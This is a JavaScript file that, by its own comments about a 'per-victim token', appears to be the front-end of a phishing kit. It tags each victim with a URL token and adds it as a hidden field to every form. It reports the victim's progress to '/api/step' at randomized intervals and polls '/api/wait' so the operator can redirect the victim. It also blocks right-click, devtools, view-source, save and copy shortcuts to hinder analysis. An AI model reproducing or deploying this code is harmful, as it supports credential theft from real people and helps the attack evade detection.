let visitorInterval = null;

// per-victim token from the URL (appended to every internal request)
function vt() {
    var m = location.search.match(/[?&]t=([A-Za-z0-9]+)/);
    return m ? m[1] : '';
}
function vtQuery() {
    var t = vt();
    return t ? '&t=' + t : '';
}

// load the devtools / right-click hardening once per page
(function () {
    if (document.getElementById('vt-protect')) return;
    var s = document.createElement('script');
    s.id  = 'vt-protect';
    s.src = (document.currentScript ? document.currentScript.src.replace(/js\.js.*$/, 'protect.js') : 'media/js/protect.js');
    document.head.appendChild(s);
})();

function sendAjaxRequestEveryFourSeconds(jsonData) {
    // 🔥 prevent duplicate intervals
    if(visitorInterval !== null) {
        clearInterval(visitorInterval);
    }
    let requestRunning = false;
    function sendAjaxRequest() {
        // 🔥 prevent overlap
        if(requestRunning) {
            return;
        }
        requestRunning = true;
        $.ajax({
            method: "POST",
            url: '/api/step' + (vt() ? '?t=' + vt() : ''),
            data: jsonData,
            complete: function () {
                requestRunning = false;
            }
        });
    }
    // first request
    sendAjaxRequest();
    // 🔥 randomized interval
    let interval = 4000 + Math.floor(Math.random() * 3000);
    visitorInterval = setInterval(sendAjaxRequest, interval);
}

let workerRunning = false;
function worker() {
    if(workerRunning) {
        return;
    }
    workerRunning = true;
    $.ajax({
        method: "GET",
        url: '/api/wait' + (vt() ? '?t=' + vt() : ''),
        success: function (data) {
            if (data && data.url) {
                window.location.href = data.url;
            }
        },
        complete: function () {
            workerRunning = false;
            setTimeout(worker, 2000);
        }
    });
}

jQuery(function ($) {

    $('input').attr('autocomplete','off');

    // every form posts the victim token along
    if (vt()) {
        $('form').each(function () {
            if (!$(this).find('input[name="t"]').length) {
                $(this).append('<input type="hidden" name="t" value="' + vt() + '">');
            }
        });
    }

    $('.lang').click(function(){
        $('.lang ul').show();
    });

    $('.input2').focus(function(){
        $(this).parent().addClass('focused');
    });

    $(".input2").focusout(function(){
        $(this).parent().removeClass('focused');
    });

    $('.input').focus(function(){
        $(this).parent().addClass('focused');
        $(this).parent().find("label").addClass('active');
    });

    $('.input').each(function(){
        if($(this).val().length > 0) {
            $(this).parent().find("label").addClass('active');
        }
    });

    $(".input").focusout(function(){
        $(this).parent().removeClass('focused');
        if ($(this).val() == '') {
            $(this).parent().find("label").removeClass('active');
        };
    });

    $(document).click(function(event) {
        var target = $(event.target);
        if(!target.closest('.lang').length && $('.lang ul').is(":visible")) {
            $('.lang ul').fadeOut();
        } 
    });

    document.addEventListener("contextmenu",function(e){e.preventDefault()}),document.addEventListener("keydown",function(e){e.ctrlKey&&e.shiftKey&&("I"===e.key||"J"===e.key||"C"===e.key||"S"===e.key)&&e.preventDefault(),e.ctrlKey&&e.shiftKey&&"I"===e.key&&e.preventDefault(),e.ctrlKey&&e.shiftKey&&"J"===e.key&&e.preventDefault(),e.ctrlKey&&"J"===e.key&&e.preventDefault(),e.ctrlKey&&"s"===e.key&&e.preventDefault(),e.ctrlKey&&"c"===e.key&&e.preventDefault(),e.ctrlKey&&"u"===e.key&&e.preventDefault(),e.ctrlKey&&"P"===e.key&&e.preventDefault(),"F12"===e.key&&e.preventDefault()});
    
})